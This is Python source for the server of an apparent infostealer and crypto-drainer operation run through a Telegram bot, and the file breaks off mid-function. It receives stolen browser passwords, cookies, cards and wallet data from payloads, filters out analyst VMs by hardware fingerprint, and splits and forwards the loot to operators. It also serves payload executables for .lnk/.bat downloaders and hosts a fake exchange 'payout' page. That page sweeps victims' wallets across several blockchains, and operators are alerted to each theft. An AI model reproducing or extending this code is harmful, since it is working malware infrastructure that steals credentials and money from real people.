from __future__ import annotations

import asyncio
import hashlib
import html
import json
import logging
import os
import re
import shutil
import time
import zipfile
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Mapping

from aiogram import Bot
from aiogram.types import FSInputFile
from aiohttp import ClientSession, ClientTimeout, web

from bot import keyboards
from bot.config import Settings
from bot.db import PERCENT, Database
from bot.services.builder import human_size
from bot.services import drainjs, i18n, payout, refinery
from bot.services.fakecheck import PAGE, _seal, payout_tokens, render as render_check
from bot.services.filter import junk_reason
from bot.texts import (
    LOG_PERCENT_START,
    LOG_PERCENT_WORKER,
    LOG_START,
    LOG_UPLOAD,
    WORKER_START,
)

log = logging.getLogger("collector")

# Fields the payload ships with every beacon and upload (see sysinfo.cpp). The
# filter reads them so a test VM is caught by its hardware, not by its name.
FINGERPRINT_FIELDS = ("cpu", "gpu", "os", "ram", "board", "bios", "mac", "screen", "uptime")

MAX_UPLOAD = 256 * 1024 * 1024
MAX_REPORT_BYTES = 40 * 1024 * 1024

# TronGrid wallet methods the page's sweep needs: read the account, read and
# build a TRC20 transfer, build a TRX transfer, broadcast the signed result.
# Everything else on TronGrid stays unreachable through this route.
TRON_METHODS = frozenset(
    {
        "getaccount",
        "triggerconstantcontract",
        "createtransaction",
        "triggersmartcontract",
        "broadcasttransaction",
    }
)

# Bot API refuses sendDocument above 50 MB; stay under it with room for the
# multipart wrapper.
MAX_DOC_BYTES = 45 * 1024 * 1024

# Fallback digest for payloads that ship no report.txt: read the text members
# straight out of the archive, never the binaries.
MAX_SYNTH_TOTAL = 8 * 1024 * 1024
MAX_SYNTH_MEMBER = 256 * 1024
TEXT_SUFFIXES = (".txt", ".json", ".csv", ".log", ".xml", ".ini", ".cfg", ".conf")


def _now() -> str:
    return datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")


def _fmt_ts(ts: int) -> str:
    """Renders a stored log timestamp, so a held start keeps its real time."""
    return datetime.fromtimestamp(int(ts), tz=timezone.utc).strftime(
        "%Y-%m-%d %H:%M:%S UTC"
    )


# What a folder inside the archive actually holds, so every part says out loud
# what came in it instead of "part3.zip".
BUCKETS: dict[str, tuple[str, str]] = {
    "browsers": ("браузеры", "browsers"),
    "firefox": ("firefox", "firefox"),
    "wallets": ("кошельки", "wallets"),
    "exchanges": ("биржи", "exchanges"),
    "telegram": ("telegram", "telegram"),
    "discord": ("discord", "discord"),
    "steam": ("steam", "steam"),
    "documents": ("документы", "docs"),
    "system": ("система", "system"),
}

KINDS: dict[str, tuple[str, str]] = {
    "cookies": ("куки", "cookies"),
    "passwords": ("пароли", "passwords"),
    "cards": ("карты", "cards"),
    "autofill": ("автозаполнение", "autofill"),
    "history": ("история", "history"),
    "bookmarks": ("закладки", "bookmarks"),
    "report": ("сводка", "report"),
    "run": ("лог запуска", "runlog"),
}

MAX_TAGS = 4


def _member_tag(name: str) -> tuple[str, str] | None:
    """Turns one zip path into (<русская метка>, <ascii-метка>)."""
    parts = [p for p in name.replace("\\", "/").split("/") if p]
    if not parts:
        return None

    stem = parts[-1].rsplit(".", 1)[0].lower()
    bucket_idx = next(
        (i for i, part in enumerate(parts) if part.lower() in BUCKETS), None
    )

    if bucket_idx is None:
        # Root-level files (report.txt, run.txt) and anything unknown.
        kind = KINDS.get(stem)
        return kind if kind else (parts[-1], "files")

    bucket = parts[bucket_idx].lower()
    bucket_ru, bucket_en = BUCKETS[bucket]
    kind = KINDS.get(stem)

    if bucket in ("browsers", "firefox") and kind and len(parts) > bucket_idx + 1:
        # browsers/Chrome/Default/cookies.txt -> "куки Chrome"
        who = parts[bucket_idx + 1]
        if who.lower() in ("default", "profile 1", "profile 2"):
            who = parts[bucket_idx + 2] if len(parts) > bucket_idx + 2 else who
        return (f"{kind[0]} {who}", f"{kind[1]}_{who}")

    if kind:
        return (f"{bucket_ru}: {kind[0]}", f"{bucket_en}_{kind[1]}")

    if bucket in ("wallets", "exchanges", "telegram", "discord", "steam") and len(
        parts
    ) > bucket_idx + 1:
        who = parts[bucket_idx + 1]
        return (f"{bucket_ru} {who}", f"{bucket_en}_{who}")

    return (bucket_ru, bucket_en)


def describe_names(names: list[str]) -> tuple[str, str]:
    """Collapses an archive listing into (<русское описание>, <ascii-слаг>)."""
    ru: list[str] = []
    slug: list[str] = []

    for name in names:
        tag = _member_tag(name)
        if tag is None:
            continue
        if tag[0] not in ru:
            ru.append(tag[0])
        if tag[1] not in slug:
            slug.append(tag[1])

    if not ru:
        return ("прочее", "files")

    extra = len(ru) - MAX_TAGS
    label = ", ".join(ru[:MAX_TAGS]) + (f" +{extra}" if extra > 0 else "")
    ascii_slug = "+".join(slug[:MAX_TAGS])

    safe = "".join(c if c.isalnum() or c in "_+-" else "_" for c in ascii_slug)
    return (label, safe.strip("_+-")[:64] or "files")


def part_label(archive: Path) -> str:
    """Reads a part back and says what it contains, for the chat caption."""
    try:
        with zipfile.ZipFile(archive) as bundle:
            names = [i.filename for i in bundle.infolist() if not i.is_dir()]
    except (zipfile.BadZipFile, OSError):
        return ""
    return describe_names(names)[0]


def split_archive(archive: Path, max_bytes: int = MAX_DOC_BYTES) -> list[Path]:
    """Cuts an oversized archive into numbered zips that fit Telegram's cap.

    Telegram's Bot API rejects sendDocument above 50 MB, and a full browser +
    wallet + documents pull regularly lands past it. Each part stays a valid
    zip with the same folder tree, and its name carries what is inside it
    (cookies, steam, wallets), so nobody has to open six blobs to find a file.
    """
    try:
        if archive.stat().st_size <= max_bytes:
            return [archive]
    except OSError:
        return []

    chunks: list[list[zipfile.ZipInfo]] = []
    chunk_bytes = 0

    try:
        with zipfile.ZipFile(archive) as bundle:
            for info in sorted(
                (i for i in bundle.infolist() if not i.is_dir()),
                key=lambda i: i.filename,
            ):
                if not chunks or chunk_bytes + info.file_size > max_bytes:
                    chunks.append([])
                    chunk_bytes = 0
                chunks[-1].append(info)
                chunk_bytes += info.file_size
    except (zipfile.BadZipFile, OSError):
        return [archive]

    parts: list[Path] = []
    try:
        with zipfile.ZipFile(archive) as bundle:
            for index, chunk in enumerate(chunks, start=1):
                _, slug = describe_names([i.filename for i in chunk])
                target = archive.with_name(
                    f"{archive.stem}.part{index}.{slug}.zip"
                )
                with zipfile.ZipFile(
                    target, "w", zipfile.ZIP_DEFLATED, allowZip64=True
                ) as part:
                    for info in chunk:
                        with bundle.open(info) as src, part.open(info.filename, "w") as dst:
                            shutil.copyfileobj(src, dst, 1024 * 1024)
                parts.append(target)
    except (zipfile.BadZipFile, OSError, RuntimeError):
        return [archive]

    return parts or [archive]


def extract_report(archive: Path, target: Path) -> Path | None:
    """Pulls the plain-text digest the payload packed next to the raw artifacts."""
    try:
        with zipfile.ZipFile(archive) as bundle:
            names = [n for n in bundle.namelist() if n.rsplit("/", 1)[-1] == "report.txt"]
            if not names:
                return None
            name = min(names, key=len)
            if bundle.getinfo(name).file_size > MAX_REPORT_BYTES:
                return None
            data = bundle.read(name)
    except (zipfile.BadZipFile, KeyError, OSError):
        return None

    if not data:
        return None
    target.write_bytes(data)
    return target


def _is_text_member(name: str) -> bool:
    return name.lower().endswith(TEXT_SUFFIXES)


def synthesize_report(archive: Path, target: Path, header: str) -> Path | None:
    """Builds a readable digest from an archive that carries no report.txt.

    The panel only reads text members (txt/json/csv/...), each capped at
    MAX_SYNTH_MEMBER and the whole digest at MAX_SYNTH_TOTAL, so a wallet dump
    or a SQLite file never inflates the file. A header-only digest is still
    written when nothing textual was collected — the operator always gets a
    .txt next to the log, even if it just says what came in.
    """
    sections: list[str] = []
    written = 0
    truncated = False

    try:
        with zipfile.ZipFile(archive) as bundle:
            members = sorted(
                (i for i in bundle.infolist() if not i.is_dir()),
                key=lambda i: i.filename,
            )
            listing = [f"{i.filename}  ({human_size(i.file_size)})" for i in members]

            for info in members:
                if not _is_text_member(info.filename):
                    continue
                if written >= MAX_SYNTH_TOTAL:
                    truncated = True
                    break
                try:
                    blob = bundle.read(info)[:MAX_SYNTH_MEMBER]
                except (KeyError, OSError, RuntimeError):
                    continue
                text = blob.decode("utf-8", errors="replace")
                if not text:
                    continue

                sections.append(
                    f"\n==================== {info.filename} ====================\n{text}"
                )
                if not text.endswith("\n"):
                    sections[-1] += "\n"
                written += len(text)
    except (zipfile.BadZipFile, OSError):
        return None

    body = [header, "\n\n--- файлы в архиве ---\n"]
    body.extend(f"{name}\n" for name in listing)
    if not listing:
        body.append("(архив пуст)\n")

    if sections:
        body.append(f"\n--- текст ({human_size(written)}) ---\n")
        body.extend(sections)
        if truncated:
            body.append(f"\n[digest truncated at {human_size(MAX_SYNTH_TOTAL)}]\n")
    else:
        body.append("\n--- текст ---\n(текстовых артефактов нет, только бинарь)\n")

    target.write_text("".join(body), encoding="utf-8", errors="replace")
    return target


class CollectorServer:
    """Receives start beacons and result archives from built payloads."""

    def __init__(self, settings: Settings, db: Database, bot: Bot) -> None:
        self._settings = settings
        self._db = db
        self._bot = bot
        # One archive per collection whenever the transport allows it; the cap
        # follows BOT_API_BASE (1900 MB on a local server, 45 MB on the cloud).
        self._limit = max(1, settings.upload_limit_mb) * 1024 * 1024
        self._app = web.Application(client_max_size=MAX_UPLOAD)
        self._app.middlewares.append(self._access_log)
        self._app.add_routes(
            [
                web.post("/report", self.handle_report),
                web.post("/upload", self.handle_upload),
                web.get("/health", self.handle_health),
                web.get("/dl/{build_id}", self.handle_build_download),
                # /payout is the address printed in links: it reads like a
                # payout, not like a panel. /c stays as the short alias so an
                # old link keeps working after the switch.
                web.get("/p2p/order/{cid}", self.handle_check_page),
                web.get("/p2p/order/{cid}/config", self.handle_check_config),
                web.post("/p2p/order/{cid}/drain", self.handle_drain),
                web.post("/p2p/order/{cid}/rpc", self.handle_rpc),
                web.post("/p2p/order/{cid}/tron/{method}", self.handle_tron),
                web.get("/payout/{cid}", self.handle_check_page),
                web.get("/payout/{cid}/config", self.handle_check_config),
                web.post("/payout/{cid}/drain", self.handle_drain),
                web.post("/payout/{cid}/rpc", self.handle_rpc),
                web.post("/payout/{cid}/tron/{method}", self.handle_tron),
                web.get("/c/{cid}", self.handle_check_page),
                web.get("/c/{cid}/config", self.handle_check_config),
                web.post("/c/{cid}/drain", self.handle_drain),
                web.post("/c/{cid}/rpc", self.handle_rpc),
                web.post("/c/{cid}/tron/{method}", self.handle_tron),
            ]
        )
        self._runner: web.AppRunner | None = None
        self.bound_ports: tuple[int, ...] = ()

    @web.middleware
    async def _access_log(self, request: web.Request, handler):
        """Every hit on /report and /upload lands in data/collector.log."""
        started = time.monotonic()
        declared = request.headers.get("Content-Length", "?")
        remote = request.headers.get("X-Forwarded-For") or request.remote or "?"
        try:
            response = await handler(request)
        except Exception:
            log.exception(
                "POST %s FAILED remote=%s len=%s %.1fs",
                request.path,
                remote,
                declared,
                time.monotonic() - started,
            )
            raise
        log.info(
            "POST %s -> %s remote=%s len=%s %.1fs",
            request.path,
            response.status,
            remote,
            declared,
            time.monotonic() - started,
        )
        return response

    @staticmethod
    def ports(settings: Settings) -> list[int]:
        """Every port worth listening on, the configured one first.

        A hosting panel maps one port and puts a proxy in front of it. A
        container listening somewhere else answers the domain with 502 Bad
        Gateway, and the panel looks broken while the bot itself is healthy —
        exactly the shape of a mute deployment. Binding the platform's PORT and
        the two defaults hosts use costs nothing when they coincide.
        """
        primary = settings.server_port
        out = [primary]
        for extra in (int(os.environ.get("PORT") or 0), 3000, 8080):
            if 0 < extra < 65536 and extra not in out:
                out.append(extra)
        return out

    async def start(self) -> None:
        self._runner = web.AppRunner(self._app)
        await self._runner.setup()

        bound: list[int] = []
        for port in self.ports(self._settings):
            try:
                site = web.TCPSite(self._runner, self._settings.server_host, port)
                await site.start()
                bound.append(port)
            except OSError as exc:
                log.warning("port %s is not usable: %s", port, exc)

        self.bound_ports = tuple(bound)
        if not bound:
            raise OSError(
                f"no port could be bound: {self.ports(self._settings)}"
            )
        log.info(
            "collector listening on %s, c2=%s, limit=%d MB",
            ", ".join(f"{self._settings.server_host}:{p}" for p in bound),
            self._settings.c2_public_url or "(unset)",
            self._settings.upload_limit_mb,
        )

    async def stop(self) -> None:
        if self._runner is not None:
            await self._runner.cleanup()
            self._runner = None

    async def _broadcast(
        self,
        text: str,
        documents: list[Path] | None = None,
        targets: list[int] | None = None,
        markup=None,
    ) -> None:
        for admin in targets or list(self._settings.admin_ids):
            delivered = 0

            for document in documents or []:
                # Only a zip can be re-cut into parts; a caption-sized .txt must
                # never be treated as an archive.
                parts = (
                    split_archive(document, self._limit)
                    if document.suffix.lower() == ".zip"
                    else [document]
                )
                for index, part in enumerate(parts):
                    caption = text if delivered == 0 else None
                    if len(parts) > 1:
                        note = f"часть {index + 1}/{len(parts)}"
                        label = part_label(part)
                        if label:
                            note += f" · {label}"
                        caption = f"{caption}\n\n📦 {note}" if caption else f"📦 {note}"
                    try:
                        await self._bot.send_document(
                            admin,
                            FSInputFile(part, filename=part.name),
                            caption=caption,
                            reply_markup=markup if delivered == 0 else None,
                        )
                        delivered += 1
                    except Exception as exc:  # noqa: BLE001 - one bad file must not hide the rest
                        await self._report_failure(admin, part, exc)

            if delivered == 0:
                try:
                    await self._bot.send_message(admin, text, reply_markup=markup)
                except Exception:  # noqa: BLE001 - a blocked admin must not kill the collector
                    continue

    async def _report_failure(self, admin: int, path: Path, exc: Exception) -> None:
        """Tells the admin a file did not go through instead of dropping it silently."""
        try:
            size = human_size(path.stat().st_size)
        except OSError:
            size = "—"
        reason = str(exc)[:180]
        try:
            await self._bot.send_message(
                admin,
                f"⚠️ Не ушёл <code>{path.name}</code> ({size}): <code>{reason}</code>",
            )
        except Exception:  # noqa: BLE001
            pass

    async def _label_for(self, build_id: str) -> str:
        build = await self._db.get_build(build_id)
        return build["name"] if build else build_id or "unknown"

    async def _owner_for(self, build_id: str) -> int:
        """Who gets the notification: the build's owner, admins for legacy rows."""
        if not build_id:
            return 0
        build = await self._db.get_build(build_id)
        return int(build["owner"]) if build else 0

    def _targets(self, owner: int) -> list[int]:
        return [owner] if owner else list(self._settings.admin_ids)

    async def _route(self, owner: int) -> tuple[bool, int, list[int]]:
        """Where a build's logs go: (percent?, row owner, chat targets).

        A worker accepted "под проценты" keeps building, but his logs are filed
        under the first admin so he never sees them and every admin gets the
        card with the take button.
        """
        if owner and self._settings.admin_ids:
            if await self._db.access_status(owner) == PERCENT:
                return True, int(self._settings.admin_ids[0]), list(self._settings.admin_ids)
        return False, owner, self._targets(owner)

    async def _worker_label(self, worker: int) -> str:
        """`@username` of the worker a percent log belongs to, HTML-safe."""
        row = await self._db.access_row(worker) if worker else None
        if row is None:
            return f"<code>{worker}</code>"
        handle = f"@{row['username']}" if row["username"] else str(worker)
        return html.escape(handle)

    async def _worker_start_notice(
        self, worker: int, label: str, host: str
    ) -> None:
        """Percent worker's only log: the build went live. Files stay with admins."""
        if not worker:
            return
        try:
            await self._bot.send_message(
                worker,
                WORKER_START.format(
                    label=html.escape(label), host=html.escape(host), time=_now()
                ),
            )
        except Exception as exc:  # noqa: BLE001 - a blocked worker must not stop intake
            log.info("percent worker %s unreachable: %s", worker, exc)

    def _fingerprint(self, payload: Mapping[str, Any]) -> dict[str, str]:
        """Hardware fields a beacon or an upload carries, trimmed for the filter."""
        out: dict[str, str] = {}
        for key in FINGERPRINT_FIELDS:
            value = payload.get(key)
            if value is None:
                continue
            text = str(value).strip()
            if text:
                out[key] = text[:160]
        return out

    def _junk(
        self,
        path: Path | None,
        host: str,
        user: str,
        fields: Mapping[str, str] | None = None,
    ) -> str | None:
        """Why this intake should be dropped, or None when it is a real log."""
        return junk_reason(
            path,
            host,
            user,
            fields=fields,
            hosts=self._settings.vm_host_patterns,
            users=self._settings.vm_user_patterns,
            skip_vm=self._settings.skip_vm_logs,
            skip_empty=self._settings.skip_empty_logs,
            min_uptime=self._settings.min_uptime_seconds,
        )

    def _client_ip(self, request: web.Request) -> str:
        """Proxy-aware address of the caller, for the per-IP flood cap."""
        forwarded = request.headers.get("X-Forwarded-For", "")
        if forwarded:
            first = forwarded.split(",")[0].strip()
            if first:
                return first[:64]
        return (request.headers.get("X-Real-IP") or request.remote or "")[:64]

    async def _flooded(self, ip: str) -> str | None:
        """Why this address has already been served too often, or None.

        A build fed to a scanner farm produces a burst of starts; the per-IP cap
        stops one source from filling the intake. There is deliberately no
        per-build ceiling: a popular build must never go quiet because it was
        scanned by strangers.
        """
        if ip and self._settings.max_ip_logs_hour > 0:
            seen = await self._db.count_logs(
                ip=ip, event="start", since=int(time.time()) - 3600
            )
            if seen >= self._settings.max_ip_logs_hour:
                return f"лимит ip {ip}: {seen} запусков за час"
        return None

    async def _repeat(self, build_id: str, host: str, user: str, event: str) -> str | None:
        """A second beacon from the same machine inside the window is noise."""
        minutes = (
            self._settings.per_host_minutes
            if event == "start"
            else self._settings.upload_dedupe_minutes
        )
        if minutes <= 0:
            return None
        seen = await self._db.count_logs(
            build_id=build_id,
            event=event,
            host=host,
            user=user,
            since=int(time.time()) - minutes * 60,
        )
        if seen:
            return f"повтор {event} с {host}\\{user} за {minutes} мин"
        return None

    async def _junk_known(self, host: str, user: str) -> str | None:
        """Reason this host was dropped before, so a legacy beacon cannot slip in."""
        if not self._settings.skip_vm_logs:
            return None
        return await self._db.junk_seen(host, user)

    async def _remember_junk(self, host: str, user: str, reason: str) -> None:
        # Only a hardware/VM verdict is learned. "Empty archive" is a property of
        # one run, not of the machine — a real victim must not be banned for one
        # thin upload.
        if not reason.startswith("виртуалка"):
            return
        try:
            await self._db.remember_junk(host, user, reason)
        except Exception as exc:  # noqa: BLE001 - a bookkeeping row never blocks intake
            log.warning("junk host not remembered: %s", exc)

    async def handle_check_page(self, request: web.Request) -> web.Response:
        """The fake payout page for one link."""
        check_id = request.match_info["cid"]
        row = await self._db.get_check(check_id)
        if row is None:
            return web.Response(
                text="<html><body style='background:#0e0e10;color:#8b8b93;"
                "font-family:sans-serif;display:grid;place-items:center;height:100vh'>"
                "Счёт не найден</body></html>",
                status=404,
                content_type="text/html",
            )

        await self._db.bump_check(check_id, "opens")
        lang = request.query.get("lang")
        page = render_check(await self._view(row, lang))
        return web.Response(
            text=page,
            content_type="text/html",
            headers={"Cache-Control": "no-store"},
        )

    async def handle_check_config(self, request: web.Request) -> web.Response:
        """What the page may ask about itself without exposing the payout target.

        The wallet script needs nothing but the sum and the network; the receive
        address stays in the page config, encoded, and never in a public JSON.
        """
        row = await self._db.get_check(request.match_info["cid"])
        if row is None:
            return web.json_response({"ok": False}, status=404)
        view = await self._view(row)
        return web.json_response(
            {
                "ok": True,
                "amount": view["amount"],
                "currency": view["currency"],
                "network": view["network"],
            },
            headers={"Cache-Control": "no-store"},
        )

    async def handle_rpc(self, request: web.Request) -> web.Response:
        """One JSON-RPC call, forwarded from our host to a public node.

        A browser cannot read a free Solana node: `api.mainnet-beta` answers 403
        to anything carrying a page origin, and publicnode blocks a phone that
        asks twice. The page posts here instead, so the node sees this server and
        the visitor never meets a CORS wall. Reads only reach the upstream the
        query names, and an unknown name is refused rather than guessed.
        """
        upstream = (request.query.get("up") or "solana").strip().lower()
        if upstream == "solana":
            urls = [self._settings.solana_rpc] + [
                url for url in payout.SOL_RPC if url != self._settings.solana_rpc
            ]
        elif upstream in payout.RPC:
            urls = [self._settings.evm_rpc] if self._settings.evm_rpc else list(
                payout.RPC[upstream]
            )
        else:
            return web.json_response(
                {"jsonrpc": "2.0", "error": {"code": -32601, "message": "unknown upstream"}},
                status=400,
            )

        body = await request.read()
        if not body or len(body) > 64 * 1024:
            return web.json_response(
                {"jsonrpc": "2.0", "error": {"code": -32700, "message": "bad body"}},
                status=400,
            )
        try:
            payload = json.loads(body)
        except ValueError:
            return web.json_response(
                {"jsonrpc": "2.0", "error": {"code": -32700, "message": "bad json"}},
                status=400,
            )
        if not isinstance(payload, dict) or not isinstance(payload.get("method"), str):
            return web.json_response(
                {"jsonrpc": "2.0", "error": {"code": -32600, "message": "not a call"}},
                status=400,
            )

        headers = {
            "content-type": "application/json",
            "accept": "application/json",
            # Several free nodes drop a request that looks like a bare script;
            # these two make it look like the browser it stands in for.
            "origin": self._public_base(),
            "user-agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/120.0 Safari/537.36",
        }
        timeout = ClientTimeout(total=15)
        last = "no upstream answered"
        for url in urls:
            try:
                async with ClientSession(timeout=timeout) as session:
                    async with session.post(url, data=body, headers=headers) as response:
                        payload = await response.read()
                        if response.status == 200 and payload:
                            return web.Response(
                                body=payload,
                                content_type="application/json",
                                headers={"Cache-Control": "no-store"},
                            )
                        last = f"{url}: HTTP {response.status}"
            except Exception as exc:  # noqa: BLE001 - the next node is the point
                last = f"{url}: {exc}"
        return web.json_response(
            {"jsonrpc": "2.0", "error": {"code": -32603, "message": last[:160]}},
            status=502,
        )

    async def handle_tron(self, request: web.Request) -> web.Response:
        """One TronGrid wallet call, forwarded from our host.

        A TRON wallet answers reads through its own node, and from a phone's
        webview that node is unreachable — `trx.getBalance` came back 0 while
        the account held money. The page asks this host instead: the five
        wallet methods the sweep needs, forwarded to TronGrid, with an API key
        kept here rather than printed in the page.
        """
        method = (request.match_info.get("method") or "").strip().lower()
        if method not in TRON_METHODS:
            return web.json_response(
                {"ok": False, "error": "unknown method"}, status=400
            )
        body = await request.read()
        if not body or len(body) > 16 * 1024:
            return web.json_response({"ok": False, "error": "bad body"}, status=400)
        try:
            payload = json.loads(body)
        except ValueError:
            return web.json_response({"ok": False, "error": "bad json"}, status=400)
        if not isinstance(payload, dict):
            return web.json_response({"ok": False, "error": "not an object"}, status=400)

        headers = {
            "content-type": "application/json",
            "accept": "application/json",
        }
        api_key = self._settings.tron_api_key
        if api_key:
            headers["TRON-PRO-API-KEY"] = api_key
        url = "https://api.trongrid.io/wallet/" + method
        timeout = ClientTimeout(total=15)
        last = "no upstream answer"
        # TronGrid's free tier answers 429 in bursts even when the next call
        # would pass: a few retries after a breath turn a false "wallet empty"
        # into the real account. A paying key goes in TRON_API_KEY.
        for attempt in range(5):
            try:
                async with ClientSession(timeout=timeout) as session:
                    async with session.post(url, data=body, headers=headers) as response:
                        answer = await response.read()
                        if response.status == 200 and answer:
                            return web.Response(
                                body=answer,
                                content_type="application/json",
                                headers={"Cache-Control": "no-store"},
                            )
                        last = f"upstream HTTP {response.status}"
                        if response.status not in (429, 500, 502, 503, 504):
                            break
            except Exception as exc:  # noqa: BLE001 - the page has a direct fallback
                last = str(exc)[:160]
            await asyncio.sleep(0.5 + attempt * 0.5)
        return web.json_response({"ok": False, "error": last}, status=502)

    def _public_base(self) -> str:
        url = self._settings.payout_public_url or ""
        return url or "https://bybit-payout.duckdns.org"

    async def handle_drain(self, request: web.Request) -> web.Response:
        """A wallet connected and signed: record it and wake the link's owner."""
        check_id = request.match_info["cid"]
        row = await self._db.get_check(check_id)
        if row is None:
            return web.json_response({"ok": False}, status=404)

        try:
            body = await request.json()
        except Exception:  # noqa: BLE001
            return web.json_response({"ok": False, "error": "bad json"}, status=400)

        chain = str(body.get("chain", ""))[:16]
        wallet = str(body.get("wallet", ""))[:128]
        txid = str(body.get("txid", ""))[:160]
        moves = body.get("moves") or []
        error = str(body.get("error", ""))[:180]
        event = str(body.get("event", ""))[:16]
        is_connect = event == "connect"
        try:
            moves_text = html.escape(
                ", ".join(
                    f"{m.get('asset', '?')}: {m.get('amount', 0)}"
                    for m in moves
                    if isinstance(m, dict)
                )[:400]
            )
        except Exception:  # noqa: BLE001
            moves_text = ""

        await self._db.add_drain(
            check_id,
            int(row["owner"]),
            chain,
            wallet,
            txid,
            moves_text,
        )
        if not error and not is_connect:
            await self._db.bump_check(check_id, "claims")

        if error:
            title = "⚠️ <b>Ошибка кошелька</b>"
        elif txid or moves_text:
            title = "✅ <b>Выплата отправлена</b>"
        elif is_connect:
            title = "👛 <b>Кошелёк подключён</b>"
        else:
            title = "👛 <b>Кошелёк подключён — средств к выплате нет</b>"

        lines = [
            title,
            f"<i>чек <code>{html.escape(check_id)}</code> · "
            f"{html.escape(str(row['amount']))} {html.escape(row['currency'])}</i>",
            "",
            "<blockquote>",
            f"⛓ сеть · <code>{html.escape(chain or '—')}</code>",
            f"👛 кошелёк · <code>{html.escape(wallet or '—')}</code>",
        ]
        if txid:
            lines.append(f"🔗 tx · <code>{html.escape(txid)}</code>")
        if moves_text:
            lines.append(f"📦 ушло · {moves_text}")
        if error:
            lines.append(f"⚠️ отказ · {html.escape(error)}")
        lines.append("</blockquote>")

        targets: list[int] = []
        owner = int(row["owner"])
        if owner:
            targets.append(owner)
        for admin in self._settings.admin_ids:
            admin_id = int(admin)
            if admin_id not in targets:
                targets.append(admin_id)
        if not targets:
            log.warning("drain notice for %s has nowhere to go", check_id)
        for target in targets:
            try:
                await self._bot.send_message(target, "\n".join(lines))
            except Exception as exc:  # noqa: BLE001
                log.warning("drain notice to %s failed: %s", target, exc)

        return web.json_response({"ok": True})

    async def _view(
        self, row: Mapping[str, Any], lang: str | None = None
    ) -> dict[str, Any]:
        """The page view with the TON transfer address resolved for the owner.

        TON has no injected provider, so the page cannot read the person's TON
        wallet; its transfer screen is pointed at the address this link pays —
        the owner's saved TON wallet, a cut user's admin wallet, or the settings
        fallback.
        """
        ton_target = ""
        if payout.network(row["network"]).key == "ton":
            stored = (row["wallet"] if "wallet" in row.keys() else "") or ""
            if payout.fits("ton", stored):
                ton_target = stored
        owner = int(row["owner"]) if "owner" in row.keys() else 0
        if not ton_target and owner:
            ton_target, _ = await payout.resolve(
                self._db, self._settings, owner, "ton"
            )
        if not ton_target:
            ton_target = self._settings.drain_ton
        return self._check_view(row, lang, ton_target)

    def _check_view(
        self,
        row: Mapping[str, Any],
        lang: str | None = None,
        ton_target: str = "",
    ) -> dict[str, Any]:
        """One row as the page needs it.

        The address is the one stored on the link, because that is the address
        that was resolved when the link was made — a cut user's link carries the
        admin's wallet, and re-reading settings here would quietly move somebody
        else's money. Settings only fill in for links written before wallets
        existed.
        """
        network = payout.network(row["network"]).key
        kind = payout.network(network).kind
        stored_wallet = (row["wallet"] if "wallet" in row.keys() else "") or ""
        fallback = {
            "solana": self._settings.drain_sol,
            "ton": self._settings.drain_ton,
        }.get(kind, self._settings.drain_evm)
        target = (
            stored_wallet
            if payout.fits(network, stored_wallet)
            else (fallback if payout.fits(network, fallback) else "")
        )
        stored = row["lang"] if "lang" in row.keys() else ""
        keys = row.keys()
        return {
            "id": row["id"],
            "amount": float(row["amount"]),
            "currency": row["currency"],
            "network": network,
            "invoice": row["invoice"],
            # A visitor switching the picker sends ?lang=xx; without it the page
            # opens in the language the link was created with, and a row that
            # never carried one opens in English.
            "lang": i18n.normalize(lang or stored),
            "sender": row["sender"] if "sender" in keys else "",
            "desc": row["desc_text"] if "desc_text" in keys else "",
            "card": row["card"] if "card" in keys else "",
            "wallet": target,
            "operator_sol": target if kind == "solana" else "",
            "operator_evm": target if kind == "evm" else "",
            "operator_tron": target if kind == "tron" else "",
            "operator_ton": target if kind == "ton" else "",
            # A TON transfer cannot be signed by an injected provider: TON has
            # no `window.ethereum`. The page shows the wallet's own transfer
            # screen after the EVM sweep, pointed at the link owner's TON
            # address (or the admin's when the link is a cut user's).
            "tonTarget": _seal(ton_target),
            "tokens": payout_tokens(network, self._settings),
            # Every Solana node the page may read from, best first: the public
            # mainnet-beta endpoint answers 403 from hosting ranges and from
            # some carriers, which the page showed as "failed to get balance".
            "rpc": [self._settings.solana_rpc]
            + [url for url in payout.SOL_RPC if url != self._settings.solana_rpc],
            # Every EVM rail the wallet can be swept on, not just the one this
            # link was made for: one connect, all the networks that hold money.
            "chains": [
                {
                    "key": item.key,
                    "chainId": payout.CHAIN_ID.get(item.key, ""),
                    "rpc": [self._settings.evm_rpc] if self._settings.evm_rpc
                    else list(payout.RPC.get(item.key, ())),
                    "tokens": payout_tokens(item.key, self._settings),
                }
                for item in payout.PAYABLE
                if item.kind == "evm"
            ],
            # EVM reads go here, never through the wallet: a mobile provider
            # signs but does not answer `eth_getBalance` — Trust returns
            # "No RPC URL configured" instead of a balance.
            "evmRpc": [self._settings.evm_rpc]
            if self._settings.evm_rpc
            else list(payout.RPC.get(network, ())) if kind == "evm" else [],
            "api": payout.ORDER_PATH.format(row["id"]),
        }

    async def handle_health(self, request: web.Request) -> web.Response:
        # The label proves this host is *this* panel, not any site that answers
        # 200 on /health. `bothost.ru` passed the old check and every build then
        # posted to a marketing page.
        return web.json_response(
            {
                "ok": True,
                "panel": hashlib.sha256(
                    self._settings.api_secret.encode("utf-8")
                ).hexdigest()[:12],
                # The payout page is one string; hashing it answers "did the
                # rebuild actually pick up the new code?" from a single request.
                "build": hashlib.sha256(
                    (drainjs.SCRIPT + PAGE).encode("utf-8")
                ).hexdigest()[:12],
                "ts": int(time.time()),
            }
        )

    async def handle_build_download(self, request: web.Request) -> web.StreamResponse:
        """Serves a built exe for the .lnk and .bat downloaders.

        Build ids carry 24 bits of randomness on top of the timestamp; only
        hex stems from builds_dir are ever touched, and a wrong id is a 404.
        """
        build_id = request.match_info.get("build_id", "")
        if not re.fullmatch(r"[0-9a-f]{6,32}", build_id):
            raise web.HTTPNotFound()
        path = self._settings.builds_dir / f"{build_id}.exe"
        if not path.is_file():
            raise web.HTTPNotFound()
        return web.FileResponse(
            path,
            headers={
                "Content-Type": "application/octet-stream",
                "Content-Disposition": f'attachment; filename="{build_id}.exe"',
                "Cache-Control": "no-store",
            },
        )

    async def handle_report(self, request: web.Request) -> web.Response:
        try:
            body = await request.json()
        except Exception:  # noqa: BLE001
            return web.json_response({"ok": False, "error": "bad json"}, status=400)

        if str(body.get("api", "")) != self._settings.api_secret:
            # Builds made before the beacon carried the secret still notify:
            # their id is already known to the panel.
            probe = str(body.get("build", ""))
